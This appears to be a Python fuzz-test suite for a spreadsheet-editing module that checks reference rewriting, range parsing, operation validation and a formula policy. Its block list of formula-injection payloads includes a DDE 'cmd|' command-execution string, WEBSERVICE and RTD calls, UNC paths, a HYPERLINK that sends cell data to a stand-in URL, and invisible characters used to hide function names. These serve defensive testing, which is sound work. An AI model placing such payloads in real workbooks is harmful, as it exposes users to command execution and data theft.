# SPDX-FileCopyrightText: 2026 Veyllo GmbH
# SPDX-License-Identifier: AGPL-3.0-or-later
# Additional permissions and terms under AGPL Section 7: see LICENSING.md
"""Seeded fuzz of the four surfaces of vaf/core/workbook_edit.py that read model text or
file text: `rewrite_references` (a text transform over a parser), `parse_range` (a parser),
the formula policy (a classifier) and `check_operations` (a validator of model input).

Every draw is seeded; ``VAF_FUZZ_DRAWS`` raises the counts outside the suite (the larger runs
belong under ``nice -n 19 taskset -c 0-3``).

The oracle of the rewrite is the grammar's own tree: every reference node knows its shifted
and its renamed form, computed here from the rule as stated (Excel's), not by the code under
test.
"""
import os
import random
import re

import pytest

pytest.importorskip("openpyxl")

from vaf.core import workbook_edit  # noqa: E402
from vaf.core.workbook_edit import (MAX_COL, MAX_ROW, WorkbookOperationError,  # noqa: E402
                                    check_operations, parse_range, prepare_formula,
                                    rewrite_references)


def _draws(default: int) -> int:
    extra = os.environ.get("VAF_FUZZ_DRAWS")
    return int(extra) if extra else default


# ---- the grammar -----------------------------------------------------------------------------

def _letters(col: int) -> str:
    out = ""
    while col:
        col, rest = divmod(col - 1, 26)
        out = chr(65 + rest) + out
    return out


def _needs_quotes(name: str) -> bool:
    """Excel's rule for a reference prefix, written down separately from the code."""
    if not re.fullmatch(r"[A-Za-z_][A-Za-z0-9_.]*", name):
        return True
    if re.fullmatch(r"[A-Za-z]{1,3}[0-9]+", name):
        return True
    if re.fullmatch(r"[Rr][0-9]*[Cc]?[0-9]*|[Cc][0-9]*", name):
        return True
    return name.upper() in ("TRUE", "FALSE")


def _prefix(name: str) -> str:
    return "'" + name.replace("'", "''") + "'" if _needs_quotes(name) else name


class _Draw:
    def __init__(self, rng, home: str, target: str, row: int, count: int, new_name: str,
                 vary_case: bool = True, foreign: bool = True, at: bool = True):
        self.vary_case, self.foreign, self.at = vary_case, foreign, at
        self.rng, self.home, self.target = rng, home, target
        self.row, self.count, self.new_name = row, count, new_name
        self.rows_used: list = []
        self.sheets = [home, target, "Other", "It's", "Q 1", "data", "Sales.2026"]
        if not vary_case:
            # Another sheet that differs from the target only in case comes back in the
            # target's case from a reverse rename.
            self.sheets = [s for s in self.sheets
                           if s == target or s.casefold() != target.casefold()]

    def row_number(self) -> int:
        r = self.rng
        pick = r.random()
        if pick < 0.25:
            n = self.row + r.randint(-2, 2)
        elif pick < 0.35:
            n = MAX_ROW - r.randint(0, self.count + 2)
        elif pick < 0.4:
            n = r.choice([1, MAX_ROW])
        else:
            n = r.randint(1, 3_000)
        n = min(max(n, 1), MAX_ROW)
        self.rows_used.append(n)
        return n

    def shift(self, first: int, last: int):
        if last < self.row:
            return first, last
        if first >= self.row:
            first += self.count
            if first > MAX_ROW:
                return None
        return first, min(last + self.count, MAX_ROW)

    def ref(self):
        """(text, inserted text, renamed text) of one reference."""
        r = self.rng
        sheet = r.choice([None, None, None] + self.sheets)
        if sheet is not None and self.vary_case and r.random() < 0.3:
            sheet = r.choice([sheet.upper(), sheet.lower(), sheet])
        d = lambda: "$" if r.random() < 0.3 else ""  # noqa: E731
        form = r.choice(["cell", "cell", "range", "range", "rows", "cols"])
        if form == "cell":
            col, row, dc, dr = r.randint(1, MAX_COL), self.row_number(), d(), d()
            body = f"{dc}{_letters(col)}{dr}{row}"
            moved = self.shift(row, row)
            shifted = "#REF!" if moved is None else f"{dc}{_letters(col)}{dr}{moved[0]}"
        elif form == "range":
            c1, c2 = sorted((r.randint(1, MAX_COL), r.randint(1, MAX_COL)))
            r1, r2 = sorted((self.row_number(), self.row_number()))
            marks = [d() for _ in range(4)]
            body = f"{marks[0]}{_letters(c1)}{marks[1]}{r1}:{marks[2]}{_letters(c2)}{marks[3]}{r2}"
            moved = self.shift(r1, r2)
            shifted = "#REF!" if moved is None else (
                f"{marks[0]}{_letters(c1)}{marks[1]}{moved[0]}:"
                f"{marks[2]}{_letters(c2)}{marks[3]}{moved[1]}")
        elif form == "rows":
            r1, r2 = sorted((self.row_number(), self.row_number()))
            a, b = d(), d()
            body = f"{a}{r1}:{b}{r2}"
            moved = self.shift(r1, r2)
            shifted = "#REF!" if moved is None else f"{a}{moved[0]}:{b}{moved[1]}"
        else:
            c1, c2 = sorted((r.randint(1, MAX_COL), r.randint(1, MAX_COL)))
            body = f"{d()}{_letters(c1)}:{d()}{_letters(c2)}"
            shifted = body
        on = (sheet if sheet is not None else self.home).casefold()
        inserted_body = shifted if on == self.target.casefold() else body
        prefix = "" if sheet is None else _prefix(sheet) + "!"
        # openpyxl's tokenizer reads "@" only before an unquoted reference.
        at = "@" if self.at and not prefix.startswith("'") and r.random() < 0.05 else ""
        renamed_prefix = prefix
        if sheet is not None and sheet.casefold() == self.target.casefold():
            renamed_prefix = _prefix(self.new_name) + "!"
        return (at + prefix + body, at + prefix + inserted_body, at + renamed_prefix + body)

    def leaf(self):
        r = self.rng
        pick = r.random()
        if pick < 0.55:
            return self.ref()
        if pick < 0.65:
            text = f"{r.randint(0, 999)}" + r.choice(["", ".5", "E+3", "%"])
        elif pick < 0.72:
            inner = r.choice(["A1", "B2:B10", "Data!A1", "x", "", 'say ""hi""', "[1]S!A1"])
            text = f'"{inner}"'
        elif pick < 0.77:
            text = r.choice(["TRUE", "FALSE", "#N/A", "#DIV/0!", "#REF!"])
        elif pick < 0.85:
            text = r.choice(["Total", "my_name", "T1[Col]", "T1[[#Headers],[A]]", "[@Col]",
                             "Sheet1:Sheet3!A1", "_xlfn.ANCHOR"]
                            + (["[1]S!B2"] if self.foreign else []))
        else:
            text = f'INDIRECT("{r.choice(["A1", "Data!B7"])}")'
        return text, text, text

    def expr(self, depth: int = 0):
        r = self.rng
        if depth >= 6 or r.random() < 0.45:
            return self.leaf()
        pick = r.random()
        if pick < 0.4:
            name = r.choice(["SUM", "IF", "MAX", "ROUND", "VLOOKUP", "COUNTIF"])
            args = [self.expr(depth + 1) for _ in range(r.randint(1, 3))]
            sep = r.choice([",", ", ", " ,"])
            return tuple(f"{name}(" + sep.join(a[i] for a in args) + ")" for i in range(3))
        if pick < 0.8:
            a, b = self.expr(depth + 1), self.expr(depth + 1)
            op = r.choice(["+", "-", "*", "/", "&", "^", "=", "<>", " + "])
            return tuple(a[i] + op + b[i] for i in range(3))
        if pick < 0.9:
            a = self.expr(depth + 1)
            return tuple(f"({a[i]})" for i in range(3))
        a = self.expr(depth + 1)
        return tuple(f"-{a[i]}" for i in range(3))


def _formula(rng, home="Home", target=None, row=None, count=None, new_name="Renamed X",
             **kinds):
    target = target or rng.choice(["Home", "Data", "It's", "Q 1"])
    row = row or rng.randint(1, 2_500)
    count = count or rng.choice([1, 2, 5, 100, 10_000])
    draw = _Draw(rng, home, target, row, count, new_name, **kinds)
    text, inserted, renamed = draw.expr()
    return draw, "=" + text, "=" + inserted, "=" + renamed


def test_fuzz_rewrite_references_against_the_grammar():
    """(a) the insert and the rename give the grammar's own expected text; (b) an insert
    below every referenced row leaves the text byte-identical; (c) a rename and the reverse
    rename give the input back; (d) nothing raises, also for one-character mutations."""
    rng = random.Random(516_001)
    mismatches = []
    for _ in range(_draws(2_000)):
        draw, text, inserted, renamed = _formula(rng)
        got = rewrite_references(text, draw.home, insert=(draw.target, draw.row, draw.count))
        if got != inserted:
            mismatches.append(("insert", text, draw.target, draw.row, draw.count, got,
                               inserted))
        got = rewrite_references(text, draw.home, rename=(draw.target, draw.new_name))
        if got != renamed:
            mismatches.append(("rename", text, draw.target, got, renamed))
        below = max(draw.rows_used, default=0) + 1
        if below <= MAX_ROW:
            got = rewrite_references(text, draw.home, insert=(draw.target, below, 7))
            if got != text:
                mismatches.append(("below", text, below, got))
        mutated = list(text)
        mutated[rng.randrange(1, len(mutated))] = rng.choice("()'\":!,$[]{}|#@ +A1")
        rewrite_references("".join(mutated), draw.home, insert=(draw.target, draw.row, 3))
    assert mismatches == [], mismatches[:5]


def test_fuzz_rename_round_trip():
    """(c) with the target written in its own case: rename, then rename back, is the input."""
    rng = random.Random(516_002)
    mismatches = []
    for _ in range(_draws(2_000)):
        # No "@": the renamed text puts it before a quoted name, which openpyxl's tokenizer
        # does not read, so the reverse leaves it (the formula is named in the warnings).
        draw, text, _inserted, _renamed = _formula(rng, vary_case=False, at=False)
        forward = rewrite_references(text, draw.home, rename=(draw.target, draw.new_name))
        back = rewrite_references(forward, draw.home, rename=(draw.new_name, draw.target))
        if back != text:
            mismatches.append((text, forward, back))
    assert mismatches == [], mismatches[:5]


# ---- parse_range ----------------------------------------------------------------------------

_A1_ALPHABET = "ABCXYZabcxfdFE0123456789$:"


def _near_valid(rng) -> str:
    pick = rng.random()
    col = _letters(rng.choice([1, 26, 27, 702, 703, 16_384, 16_385, rng.randint(1, 20_000)]))
    row = rng.choice([0, 1, 9, 1_048_576, 1_048_577, rng.randint(1, 2_000_000)])
    lead = "0" if rng.random() < 0.1 else ""
    col = col.lower() if rng.random() < 0.2 else col
    dollar = "$" if rng.random() < 0.3 else ""
    cell = f"{dollar}{col}{dollar if rng.random() < 0.5 else ''}{lead}{row}"
    if pick < 0.4:
        return cell
    if pick < 0.8:
        return f"{cell}:{_near_valid(rng) if rng.random() < 0.3 else cell[::-1] if rng.random() < 0.1 else cell}"
    if pick < 0.9:
        return f"{col}:{_letters(rng.randint(1, 17_000))}"
    return f"{row}:{rng.randint(0, 1_100_000)}"


def test_fuzz_parse_range():
    """Accepted text is within Excel's bounds and, on the well-formed subset, what openpyxl's
    range_boundaries reads; nothing but ValueError is raised."""
    from openpyxl.utils.cell import range_boundaries
    rng = random.Random(516_003)
    mismatches = []
    for i in range(_draws(3_000)):
        if i % 2:
            text = "".join(rng.choice(_A1_ALPHABET) for _ in range(rng.randint(0, 80)))
        else:
            text = _near_valid(rng)
        try:
            area = parse_range(text)
        except ValueError:
            continue
        if not (1 <= area.min_col <= area.max_col <= MAX_COL
                and 1 <= area.min_row <= area.max_row <= MAX_ROW) or len(text) > 64:
            mismatches.append((text, area))
            continue
        try:
            theirs = range_boundaries(text)
        except Exception:
            mismatches.append((text, area, "openpyxl refused"))
            continue
        if area.kind == "cols":
            theirs = (theirs[0], 1, theirs[2], MAX_ROW)
        elif area.kind == "rows":
            theirs = (1, theirs[1], MAX_COL, theirs[3])
        ordered = (min(theirs[0], theirs[2]), min(theirs[1], theirs[3]),
                   max(theirs[0], theirs[2]), max(theirs[1], theirs[3]))
        if ordered != tuple(area)[:4]:
            mismatches.append((text, area, theirs))
    assert mismatches == [], mismatches[:5]


# ---- the formula policy -------------------------------------------------------------------

_REFUSED = ['WEBSERVICE("https://x")', "IMAGE(1)", "RTD(1,2)", "CALL(1)", "REGISTER.ID(1)",
            "EXEC(1)", "STOCKHISTORY(1)", "LET(x,1,x)", "LAMBDA(x,x)", "[1]S!A1",
            "'C:\\x\\[b.xlsx]S'!A1", "'C:\\x\\S'!A1", "'/tmp/b'!A1", "cmd|'/c calc'!A1",
            "_xlfn.WEBSERVICE(1)",
            # A qualifier anywhere in an operand, and a function call's own qualifier.
            "[1]!f(1)", "'C:\\x\\[b.xlsx]S'!foo(1)", "Sheet1!WEBSERVICE(1)",
            "A!A1:'/x'!A1", "SUM(A1:'\\\\h\\s\\[a.xlsx]S'!B2)",
            # HYPERLINK with a file or a computed target; ";" between arguments.
            'HYPERLINK("\\\\h\\s","x")', 'HYPERLINK("https://e/?d="&A1,"x")',
            "SUM(A1;A2)", "IF(1;2;3)",
            # Stacked and unknown storage prefixes; LibreOffice's DDE().
            "_xlfn._xlfn.WEBSERVICE(1)", "_xlws._xlfn.WEBSERVICE(1)",
            "_xlfn._xludf.WEBSERVICE(1)", "_xlpm.RTD(1)", "DDE(1,2,3)"]
# Invisible characters that are neither whitespace nor format characters (combining marks,
# Hangul fillers, the blank Braille pattern): placed inside a function's name.
_IN_NAME = ["\u034f", "\u0300", "\u20dd", "\ufe0f", "\u180b", "\u17b4", "\u115f",
            "\u1160", "\u3164", "\uffa0", "\u2800"]
# Empty qualifiers and an empty quoted name, placed before a workbook or path qualifier.
_EMPTY = ["!", "!!", "''", "''!", "!''"]
# Whitespace other than a space or a line break, and invisible format characters: inside a
# function's token they hid the function from the name check.
_HIDDEN = ["\t", "\r", "\u00a0", "\u3000", "\u200b", "\ufeff", "\u2060", "\u2009"]


def _case(rng, text: str) -> str:
    return "".join(c.upper() if rng.random() < 0.5 else c.lower() for c in text) \
        if rng.random() < 0.5 else text


def test_fuzz_formula_policy():
    """A refused construct at a random place, in random case and spacing: refused exactly
    when it stands outside a string literal."""
    rng = random.Random(516_004)
    mismatches = []
    for _ in range(_draws(2_000)):
        draw, base, _i, _r = _formula(rng, foreign=False, at=False)
        try:
            prepare_formula(base)
        except ValueError as e:
            mismatches.append(("base refused", base, str(e)))
            continue
        construct = rng.choice(_REFUSED)
        if not construct.startswith(("'", "[")):
            construct = _case(rng, construct)
        name = re.match(r"[A-Za-z_.]+(?=\()", construct)
        if "!" in construct and construct.startswith(("[", "'")) and rng.random() < 0.3:
            # An empty qualifier or an empty quoted name before a workbook qualifier: the
            # scan must judge what follows them as well.
            construct = rng.choice(_EMPTY) + construct
        elif name and rng.random() < 0.3:
            at = rng.randint(0, name.end())
            construct = construct[:at] + rng.choice(_IN_NAME) + construct[at:]
        elif rng.random() < 0.3:
            # A hidden character before the construct, or alone in place of it.
            construct = rng.choice(_HIDDEN) + (construct if rng.random() < 0.5 else "1")
        inside = rng.random() < 0.4
        piece = '"' + construct.replace('"', '""') + '"' if inside else construct
        space = rng.choice(["", " ", "  "])
        body = base[1:]
        place = rng.random()
        if place < 0.33:
            text = f"={piece}{space}+{space}{body}"
        elif place < 0.66:
            text = f"={body}{space}&{space}{piece}"
        else:
            text = f"=SUM({body},{space}{piece})"
        if rng.random() < 0.2:
            # A quoted sheet name holding a double quote, before the rest: it opens no string.
            text = "='a\"b'!A1&" + text[1:]
        try:
            prepare_formula(text)
            refused = False
        except ValueError:
            refused = True
        if refused != (not inside):
            mismatches.append((text, inside))
    assert mismatches == [], mismatches[:5]


# ---- check_operations ------------------------------------------------------------------------

def _value(rng, depth: int = 0, budget=None):
    """A random JSON value. The nodes are counted (``budget``), so the tree stays a few
    hundred nodes whatever the draw; a chain reaches the funnel's 100 levels."""
    budget = budget if budget is not None else [rng.choice([8, 40])]
    budget[0] -= 1
    pick = rng.random()
    if rng.random() < 0.02:
        chain = rng.choice([None, 1, "x"])
        for _ in range(100):
            chain = [chain] if rng.random() < 0.5 else {"values": chain}
        return chain
    if depth > 100 or budget[0] <= 0 or pick < 0.3:
        return rng.choice([None, True, False, 0, -1, 1.5, float(2 ** 60), 10 ** 30, "", "x",
                           "A1", "=SUM(A1)", "#D9D9D9", "B:B", "3:3", "=WEBSERVICE(1)",
                           "set_values", "format", "a" * rng.choice([1, 40, 33_000])])
    if pick < 0.65:
        return [_value(rng, depth + 1, budget) for _ in range(rng.randint(0, 4))]
    keys = ["op", "start", "values", "range", "sheet", "bold", "fill", "name", "row", "count",
            "cell", "index", "merge", "column_width", "border", "font_size", "zz", ""]
    return {rng.choice(keys): _value(rng, depth + 1, budget) for _ in range(rng.randint(0, 5))}


_WRONG = [None, True, 0, -1, 7, 1.5, float("inf"), float("nan"), "", "x", "A1", [], [[]],
          [[None]], [1, [2]], {}, {"op": "x"}, [{"a": 1}], "=SUM(", 2 ** 70]


def _operation(rng):
    op = rng.choice(list(workbook_edit._OPS))
    required, optional = workbook_edit._OPS[op]
    out = {"op": op}
    # Sorted: a set's order differs between processes, and the seed must give one input.
    for key in sorted(required) + rng.sample(sorted(optional), k=min(2, len(optional))):
        pick = rng.random()
        if pick < 0.3:
            # Every field gets every wrong type in turn: a number for a list, a list for a
            # name, a dict for a cell.
            out[key] = rng.choice(_WRONG)
            continue
        out[key] = _value(rng) if pick < 0.6 else {
            "start": "A1", "values": [[1, "x", None]], "range": rng.choice(["A1:B2", "C:C"]),
            "sheet": "Sheet1", "name": "Q2", "row": rng.randint(-1, 5), "count": 2,
            "cell": "B2", "index": 0, "bold": True, "fill": "#FFFFFF"}.get(key, _value(rng))
    return out


def test_fuzz_check_operations():
    """Random shapes: the check returns, or raises WorkbookOperationError whose index is None
    or inside the list; no other exception; what passes holds the caps."""
    rng = random.Random(516_005)
    bad = []
    for _ in range(_draws(1_000)):
        if rng.random() < 0.2:
            operations = _value(rng)
        else:
            count = rng.choice([0, 1, 2, 5, 201])
            if count == 201:
                operations = [_operation(rng)] * count
            else:
                operations = [_operation(rng) if rng.random() < 0.8 else _value(rng)
                              for _ in range(count)]
        try:
            check_operations(operations)
        except WorkbookOperationError as e:
            if not (e.index is None or (isinstance(operations, list)
                                         and 0 <= e.index < len(operations))):
                bad.append(("index", e.index, str(e)[:80]))
            if not str(e).isprintable() or len(str(e)) > 400:
                bad.append(("text", str(e)[:80]))
            continue
        except Exception as e:  # the property: nothing else escapes
            bad.append((type(e).__name__, str(e)[:120], repr(operations)[:200]))
            continue
        if not (isinstance(operations, list) and 0 < len(operations) <= 200):
            bad.append(("passed", repr(operations)[:200]))
            continue
        size, cells = _caps_of(operations)
        if size > workbook_edit.MAX_OPERATIONS_BYTES or cells > workbook_edit.MAX_CELLS_PER_EDIT:
            bad.append(("over a cap", size, cells))
    assert bad == [], bad[:5]


def _caps_of(operations) -> tuple:
    """The JSON size and the cells of explicit ranges, counted here: the values written and
    the cells of a styled format range (openpyxl reads the well-formed ranges the same way,
    which the parse_range fuzz holds)."""
    import json
    from openpyxl.utils.cell import range_boundaries
    size = len(json.dumps(operations, ensure_ascii=False).encode("utf-8"))
    cells = 0
    for op in operations:
        if op.get("op") == "set_values":
            rows = op["values"] if any(isinstance(r, list) for r in op["values"]) \
                else [op["values"]]
            cells += sum(1 for row in rows for value in row if value is not None)
        elif op.get("op") == "format" and set(op) - {"op", "range", "sheet", "column_width",
                                                     "row_height", "merge"}:
            text = op["range"].replace("$", "")
            if ":" in text and (text.split(":")[0].isalpha() or text.split(":")[0].isdigit()):
                continue
            c1, r1, c2, r2 = range_boundaries(text)
            cells += (abs(c2 - c1) + 1) * (abs(r2 - r1) + 1)
    return size, cells


@pytest.mark.parametrize("operations, accepted", [
    ([{"op": "format", "range": "A1:J10000", "bold": True}], True),
    ([{"op": "format", "range": "A1:J10001", "bold": True}], False),
    ([{"op": "format", "range": "A1:J5000", "bold": True},
      {"op": "set_values", "start": "A1", "values": [[1] * 10] * 5000}], True),
    ([{"op": "format", "range": "A1:J5000", "bold": True},
      {"op": "set_values", "start": "A1", "values": [[1] * 10] * 5000 + [[1]]}], False),
    ([{"op": "set_values", "start": "A1", "values": [["x" * 30_000] * 70] * 2}], False),
    ([{"op": "set_values", "start": "A1", "values": [["x" * 30_000] * 66] * 2}], True),
])
def test_the_caps_on_both_sides(operations, accepted):
    """Valid-shaped lists on both sides of the cell cap and the 4 MB cap."""
    size, cells = _caps_of(operations)
    within = size <= workbook_edit.MAX_OPERATIONS_BYTES and \
        cells <= workbook_edit.MAX_CELLS_PER_EDIT
    assert within == accepted
    if accepted:
        check_operations(operations)
    else:
        with pytest.raises(WorkbookOperationError):
            check_operations(operations)


# ---- the qualifier scan against the unanchored search ------------------------------------

_SEARCH = re.compile(r"('(?:[^']|'')+'|[^'!:]+)!")


def _searched_refusal(text: str) -> bool:
    """The unanchored search for every x! qualifier: quadratic, so used
    here at short lengths only, as the oracle a linear scan must not fall behind."""
    return any("[" in q or "]" in q or "\\" in q or "/" in q
               for q in (m.group(1) for m in _SEARCH.finditer(text)))


def test_fuzz_the_qualifier_scan_refuses_what_the_search_refused():
    """Every operand the unanchored search refuses for another workbook or a path, the linear
    scan refuses too, at up to 24 characters drawn from the characters that matter ("!",
    quotes, brackets, slashes, colons)."""
    rng = random.Random(516_006)
    alphabet = ["!", "!", "'", "''", "[", "]", "[1]", "\\", "/", ":", "A", "S", "1", "x",
                "c.xlsx"]
    missed = []
    for _ in range(_draws(5_000)):
        text = "".join(rng.choice(alphabet) for _ in range(rng.randint(1, 8)))[:24]
        if not _searched_refusal(text):
            continue
        try:
            workbook_edit._check_qualifiers(text, frozenset())
        except ValueError:
            continue
        missed.append(text)
    assert missed == [], missed[:10]


# ---- the bracket work against openpyxl's own tokenizer -----------------------------------

def _tokenizer_bracket_work(text: str) -> tuple:
    """(the bracket groups openpyxl's tokenizer read, the brackets those reads scanned),
    counted inside the tokenizer itself: `_parse_brackets` is wrapped for one run and each
    call adds the [ and ] of the rest of the formula, what that call collects and sorts.
    The second value: whether the tokenizer read the formula to its end."""
    from openpyxl.formula import tokenizer as module
    real = module.Tokenizer._parse_brackets
    seen = [0, 0]

    def counted(self):
        rest = self.formula[self.offset:]
        seen[0] += 1
        seen[1] += rest.count("[") + rest.count("]")
        return real(self)

    module.Tokenizer._parse_brackets = counted
    try:
        module.Tokenizer(text)
        finished = True
    except module.TokenizerError:
        finished = False
    except Exception:
        finished = False
    finally:
        module.Tokenizer._parse_brackets = real
    return (seen[0], seen[1]), finished


_BRACKET_ATOMS = ["[", "]", "[a]", "T[a]", "T[[#This Row],[C]]", "[[", "]]", '"', '""',
                  '"[["', '"]"', "'", "''", "'a\"b'!", "'x[y'!", "a", "1", "+", "&", ",",
                  "(", ")", " ", "!", "#REF!", "#N/A", "#", "1E+", "{", "}", ":", ";"]


def test_fuzz_bracket_work_matches_the_tokenizer():
    """The pre-scan reads a formula as openpyxl's tokenizer reads it: where the tokenizer
    reads the formula to its end, the groups and the brackets scanned are exactly the
    tokenizer's own; where it raises, the scan never counts less than it read. Formulas
    drawn from brackets, both quote kinds (doubled too), quoted names holding ", strings of
    brackets, error codes and the characters around them."""
    rng = random.Random(516_007)
    mismatches = []
    finished_with_groups = 0
    for draw in range(_draws(3_000)):
        if draw % 2:
            text = "=" + _bracket_term(rng, 0)
        else:
            atoms = [rng.choice(_BRACKET_ATOMS) for _ in range(rng.randint(1, 40))]
            if rng.random() < 0.2:
                atoms.append('"' + rng.choice("[]") * rng.randint(1, 60) + '"')
            text = "=" + "".join(atoms)
        actual, finished = _tokenizer_bracket_work(text)
        finished_with_groups += finished and actual[0] > 0
        estimate = workbook_edit._bracket_work(text)
        if finished and estimate != actual:
            mismatches.append(("exact", text, estimate, actual))
        if not finished and (estimate[0] < actual[0] or estimate[1] < actual[1]):
            mismatches.append(("below", text, estimate, actual))
    assert mismatches == [], mismatches[:5]
    # The exact half is what proves the reading: most draws must reach it.
    assert finished_with_groups >= _draws(3_000) // 4, finished_with_groups


def _bracket_text(rng) -> str:
    """A string literal holding brackets, the other quote kind and doubled quotes."""
    inner = "".join(rng.choice(["[", "]", "'", '""', "a", "[[", "]]"])
                    for _ in range(rng.randint(0, 30)))
    return '"' + inner + '"'


def _bracket_term(rng, depth: int) -> str:
    """A formula the tokenizer reads to its end: structured references (nested too), quoted
    sheet names holding a ", strings of brackets, error codes, functions and operators."""
    pick = rng.random()
    if depth > 3 or pick < 0.5:
        return rng.choice([
            "T[a]", "T[[#This Row],[C]]", "Tab[[#Headers],[A]:[B]]", "[@Col]",
            "'a\"b'!A1", "'x[y'!B2", "Sheet1!T[a]", "A1", "1", "#REF!", "#N/A",
            _bracket_text(rng), _bracket_text(rng)])
    if pick < 0.8:
        op = rng.choice(["+", "&", "*", "-", " "]) if pick < 0.75 else ","
        if op == ",":
            return "(" + _bracket_term(rng, depth + 1) + "," + _bracket_term(rng, depth + 1) + ")"
        return _bracket_term(rng, depth + 1) + op + _bracket_term(rng, depth + 1)
    args = ",".join(_bracket_term(rng, depth + 1) for _ in range(rng.randint(1, 4)))
    return rng.choice(["SUM", "IF", "CONCAT"]) + "(" + args + ")"
